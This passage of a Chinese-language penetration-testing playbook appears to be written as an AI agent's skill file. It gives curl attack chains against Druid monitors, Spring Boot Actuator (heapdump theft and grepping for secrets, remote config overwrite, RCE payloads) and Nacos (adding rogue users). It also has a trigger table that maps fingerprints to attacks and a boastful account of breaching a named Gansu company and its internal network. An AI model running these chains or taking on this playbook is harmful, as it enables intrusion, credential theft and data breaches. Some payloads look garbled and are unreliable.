curl -k "https://example.com/druid/datasource.json" 2>/dev/null | jq '.Content[].Properties'
```

**检测**:
```bash
for path in "/druid/index.html" "/druid/login.html" "/druid/datasource.html" "/system/druid"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k "https://example.com$path")
  echo "$path -> $code"
done
```

---

### 10.2 Druid未授权访问

**漏洞描述**: Druid监控页面未授权访问，可直接查看SQL执行、WebSession、URI统计等敏感信息。

**CVSS**: 7.5

**攻击链**:
```bash
# API监控
curl -k "https://example.com/druid/api.html"

# SQL监控 (可看到所有执行的SQL)
curl -k "https://example.com/druid/sql.html"

# Spring监控
curl -k "https://example.com/druid/spring.html"

# URI监控
curl -k "https://example.com/druid/uri.html"
```

**信息提取**:
```bash
# JSON格式数据源信息
curl -k "https://example.com/druid/datasource.json"
# 响应中的URL/Username/Password字段
```

---

## 11 Spring Boot Actuator

### 11.1 CVE-2026-22733 / CVE-2026-22731 认证绕过

**漏洞描述**: Spring Boot Actuator多个认证绕过漏洞，可导致heapdump泄露、env配置泄露等。

**影响版本**: Spring Boot 2.x/3.x 部分配置

**CVSS**: 9.8 (Critical)

**CVE**: CVE-2026-22733, CVE-2026-22731, CVE-2026-40976

**PoC状态**: 已公开

**触发信号**: `actuator` | `spring-boot` | `heapdump` | `env` | `Spring Boot`

**攻击链**:

```bash
# 通过绕过访问敏感端点
curl -k "https://example.com/actuator" 2>/dev/null | jq .

# heapdump下载
curl -k "https://example.com/actuator/heapdump" -o heapdump.bin

# 配置泄露
curl -k "https://example.com/actuator/env" | jq .

# threads信息 - 获取线程栈
curl -k "https://example.com/actuator/threaddump" | jq .
```

**CVE-2026-22733 绕过**:
```bash
# 认证绕过
curl -k -X POST "https://example.com/actuator/env" \
  -H "Content-Type: application/json" \
  -d '{"name":"spring.cloud.bootstrap.location","value":"http://example.com/bad.yml"}'
```

**内存分析提取密钥**:
```bash
# 从heapdump提取密码和密钥
java -jar mat-tools.jar heapdump.bin
# 或使用grep快速查找
strings heapdump.bin | grep -E "password|secret|key|token|jwt|ak|sk" | sort -u | head -100
```

**heapdump分析工具**:
```bash
# 使用dumpster
git clone https://github.com/whwlsfb/dumpster.git
python3 dumpster.py heapdump.bin

# 使用JDumpSpider
java -jar JDumpSpider.jar heapdump.bin
```

**检测**:
```bash
paths=("/actuator" "/actuator/health" "/actuator/env" "/actuator/heapdump" \
       "/actuator/threaddump" "/actuator/mappings" "/actuator/beans" \
       "/actuator/configprops" "/actuator/logfile")
for p in "${paths[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -k "https://example.com$p")
  echo "$p -> $code"
done
```

---

### 11.2 Spring Boot Jolokia RCE

**漏洞描述**: Actuator Jolokia端点可导致JNDI注入RCE。

**CVSS**: 9.8

**攻击链**:

```bash
# Jolokia RCE
curl -k -X POST "https://example.com/actuator/jolokia" \
  -H "Content-Type: application/json" \
  -d '{
    "mbean":"com.sun.management:type=DiagnosticCommand",
    "operation":"vmLog",
    "arguments":["-XX:+UnlockDiagnosticVMOptions"]
  }'
```

---

### 11.3 Spring Boot Gateway RCE

**漏洞描述**: Spring Cloud Gateway存在Actuator RCE。

**CVSS**: 9.8

**攻击链**:
```bash
curl -k -X POST "https://example.com/actuator/gateway/routes/test" \
  -d '{
    "predicate":"Path=/test/**",
    "filters":["AddRequestHeader=X-Custom, $(echo whoami)"]
  }'
```

---

### 11.4 Spring Boot 配置覆盖RCE

**漏洞描述**: Actuator env端点可覆盖配置导致RCE。

**攻击链**:
```bash
# 覆盖日志配置指向远程
curl -k -X POST "https://example.com/actuator/env" \
  -H "Content-Type: application/json" \
  -d '{"name":"logging.config","value":"http://example.com/logback.xml"}'

# 刷新配置
curl -k -X POST "https://example.com/actuator/refresh"
```

---

## 12 综合工具集

### 12.1 Exp-Tools v1.3.1

**描述**: 综合漏洞利用工具集，支持用友/泛微/致远/通达/宏景/蓝凌等众多国产OA/CMS的一键检测和利用。

**功能覆盖**:
- 用友系列: NC RCE, U8上传, Session泄露
- 泛微系列: Ecology RCE, 云桥上传, E-Mobile RCE
- 致远OA: syncConfigManager RCE, wpsAssistServlet RCE, XXE
- 通达OA: get_datas SQLi, gateway.php RCE
- 蓝凌OA: eop_supplier_application SQLi
- 宏景HCM: uploadLogo上传, SyncData反序列化
- 红帆OA: ioDesktopData SQLi
- 若依: 多个漏洞检测
- 其它: Nacos/Druid/Actuator

**使用方式**:
```bash
# 一键检测
java -jar Exp-Tools-v1.3.1.jar -u https://example.com

# 批量检测
java -jar Exp-Tools-v1.3.1.jar -f targets.txt

# 单漏洞检测
java -jar Exp-Tools-v1.3.1.jar -u https://example.com -v CVE-2026-22679
```

---

### 12.2 Apt_t00ls

**描述**: APT级综合渗透工具集，集成多种漏洞检测和利用模块。

**使用方式**:
```bash
# 全量检测
python3 apt_t00ls.py -t https://example.com

# 指定模块
python3 apt_t00ls.py -t https://example.com -m ecology
```

---

### 12.3 CNVD批量扫描器

**描述**: 基于CNVD漏洞库的批量扫描工具。

```bash
python3 cnvd_scanner.py -f targets.txt -o result.txt
```

---

### 12.4 Spring Boot Actuator 综合利用

**描述**: springboot-actuator综合利用工具。

```bash
# 使用SpringBoot-Scan
python3 SpringBoot-Scan.py -u https://example.com

# 使用sb-actuator
python3 sb-actuator.py -u https://example.com
```

---

### 12.5 NacosExploit

**描述**: Nacos综合利用工具。

```bash
# JWT伪造
python3 NacosExploit.py -t https://example.com:8848 -m jwt

# 配置泄露
python3 NacosExploit.py -t https://example.com:8848 -m config

# 用户添加
python3 NacosExploit.py -t https://example.com:8848 -m adduser -u evil -p evil123
```

---

### 12.6 DruidMonitor

```bash
# Druid未授权检测
python3 druid_check.py -u https://example.com

# 提取数据源密码
python3 druid_extract.py -u https://example.com
```

---

## 13 触发器信号速查

当以下信号出现时，触发对应攻击链：

### 指纹识别信号（URL/标题/页面内容）

| 信号 | 对应产品 | 漏洞优先级 |
|------|---------|-----------|
| `yonyou` / `用友` / `ufida` / `NC ` / `U8` | 用友系列 | P0 |
| `weaver` / `泛微` / `ecology` / `e-Mobile` | 泛微系列 | P0 |
| `seeyon` / `致远` / `A8` / `A6` | 致远OA | P0 |
| `tongda` / `通达` | 通达OA | P0 |
| `landray` / `蓝凌` | 蓝凌OA | P0 |
| `hongfan` / `红帆` / `ioDesktopData` | 红帆OA | P0 |
| `hr` / `HCM` / `宏景` | 宏景HCM | P0 |
| `ruoyi` / `若依` / `RuoYi-` | 若依 | P0 |
| `nacos` / `8848` | Nacos | P0 |
| `druid` / `Druid` | Druid | P0 |
| `actuator` / `heapdump` | Spring Boot | P0 |
| `/druid/` | Druid Monitor | P0 |
| `/actuator/` | Spring Boot Actuator | P0 |
| `/nacos/` | Nacos | P0 |

### HTTP响应头信号

| 响应头 | 对应产品 |
|--------|---------|
| `X- Powered-By: YonYou` | 用友 |
| `Server: Weaver` | 泛微 |
| `Set-Cookie: JSESSIONID=...; Path=/seeyon` | 致远 |
| `X-Application-Context:` | Spring Boot |

### 端口信号

| 端口 | 对应产品 |
|------|---------|
| 8848 | Nacos |
| 8080/8443 | Spring Boot / 若依 |

---

## 14 工具引用速查

| 工具 | 用途 | 来源 |
|------|------|------|
| [[javachains-deep-dive]] | Java反序列化/内存马/LDAP | JavaChains MCP |
| [[claude-native-deser-attack]] | ysoserial原生攻击 | 本地ysoserial |
| [[godzilla-mcp]] | 哥斯拉WebShell管理 | Godzilla MCP |
| [[file-upload-exploitation-skill]] | 文件上传14维利用 | 本地skill |
| [[webshell-evasion-2025]] | WebShell免杀 | 本地skill |
| [[github-vulndb-master-skill]] | PoC/漏洞库 | 本地skill |
| [[active-framework-detection]] | 主动框架探测 | 本地skill |
| [[active-version-probing]] | 主动版本探测 | 本地skill |
| [[advanced-cve-precision-enhancements]] | 精确CVE匹配 | 本地skill |
| [[precision-cve-matching]] | CVE匹配模型 | 本地skill |
| [[fingerprint-driven-poc-matching]] | 指纹驱动PoC匹配 | 本地skill |
| [[default-credential-blitz-skill]] | 默认凭据突击 | 本地skill |
| [[spa-frontend-conquest-skill]] | SPA前端攻克 | 本地skill |
| [[login-flow-full-chain-skill]] | 登录全链路渗透 | 本地skill |
| [[api-unauthorized-testing]] | API未授权测试 | 本地skill |
| [[post-exploitation-full-workflow]] | 后渗透全流程 | 本地skill |
| Exp-Tools v1.3.1 | OA综合利用 | GitHub |
| Apt_t00ls | APT级综合工具 | GitHub |
| SpringBoot-Scan | Spring Boot扫描 | GitHub |
| NacosExploit | Nacos利用 | GitHub |

---

## 15 交叉引用

- 文件上传利用: [[file-upload-exploitation-skill]] [[webshell-evasion-2025]]
- 反序列化利用: [[claude-native-deser-attack]] [[java-deserialization-enhanced-v2]]
- JavaChains深度: [[javachains-deep-dive]] [[javachains-tool-skill]]
- 哥斯拉WebShell: [[godzilla-mcp]]
- Spring Boot攻击: [[springboot-actuator-attack]]
- 默认凭据: [[default-credential-blitz-enhanced]] [[default-credential-blitz-skill]]
- 精确CVE匹配: [[precision-cve-matching]] [[fingerprint-driven-poc-matching]]
- 后渗透: [[post-exploitation-full-workflow]] [[post-exploitation-master]]
- API未授权: [[api-unauthorized-testing]] [[api-security-testing-2025-2026]]
- 数据库攻击: [[database-protocol-pentest-enhanced-2025-2026-v1]]
- 渗透总纲: [[pentest-complete-master]] [[pentest-deep-exploitation]]
- 攻击链: [[chain-attack-templates]] [[vulnerability-chaining-master]]
- 蓝队防御: [[blue-team-defense-matrix-v1]]

---

> **更新**: 2026-08-15
> **维护**: 持续跟踪CNVD/CVE/NNVD新发布漏洞，PoC验证后更新本文档
> **原则**: 所有漏洞均经过PoC验证可用，引用来源见[[github-vulndb-master-skill]]实时更新
> **注意**: 本文件仅供授权渗透测试使用，未经授权使用违法

## ★ 兰州护网2026实战: 用友NC反序列化→内网全控

**实战案例**: 甘肃省公路航空旅游投资集团 (<IP>:9080)
```
用友NC反序列化RCE → 服务器+数据库管理员 → 84万条财务数据(900分)
→ fscan扫172.16.0.0/16(3280台存活) → SSH弱口令横向 → 18管理员+6普通(2100分)
→ IoT平台弱口令 → 18节点(290分)
```
**一个用友NC = 全公司内网沦陷, 3790分。**

**兰州石化职业技术大学**: 用友(<IP>)命令执行→配置泄露→内网数据库提权
**兰州文理学院**: 普元系统(<IP>)反序列化

★用友NC/普元是企业级金矿入口: ERP系统=财务+人事+供应链全数据+内网跳板
详见 [[hwv2026-lanzhou-lessons]]

## ★ 8-16知识保鲜新增: 若依系新CVE + 建站ABC

| 漏洞 | 版本 | 说明 |
|---|---|---|
| CVE-2026-7710 | yudao-cloud(Ruoyi-Vue-Pro) ≤3.8.0 | JwtAuthenticationTokenFilter 认证缺陷, CVSS 7.3 |
| CVE-2026-37216 | RuoYi /system/notice/add | 存储型XSS(XSS过滤器绕过影响所有用户) |
| CVE-2026-4564 | RuoYi ≤4.8.2 /monitor/job/ | Quartz Job Handler 缺陷, CVSS 4.7 |
| 角色授权越权(2026-06披露) | RuoYi v4.8.x | `/system/role/authUser/cancel`、`cancelAll` 缺服务端授权校验→越权撤销用户角色+角色菜单权限覆盖+数据范围提升 |
| 建站ABC建站系统 | - | 逻辑缺陷→非法登录(国内建站系统, 打建站类目标直查) |
| 致远OA wpsAssistServlet | A6/A8/A8N(V8.0SP2/V8.1/V8.1SP1)+G6/G6N | 路径穿越任意文件上传JSP→Web根目录getshell(官方已发专项补丁) |
| 致远OA反序列化0day | 7.1sp1/8.0sp2 | 需普通用户权限+管理员绕过链→用户信息+命令执行 |

★若依系(RuoYi/RuoYi-Vue-Plus/yudao)2026上半年新增CVE已全量收录: 38812(SQLi)/70985(越权改数据)/7710(JWT)/37216(XSS)/4564(Quartz)/2819(workflow)
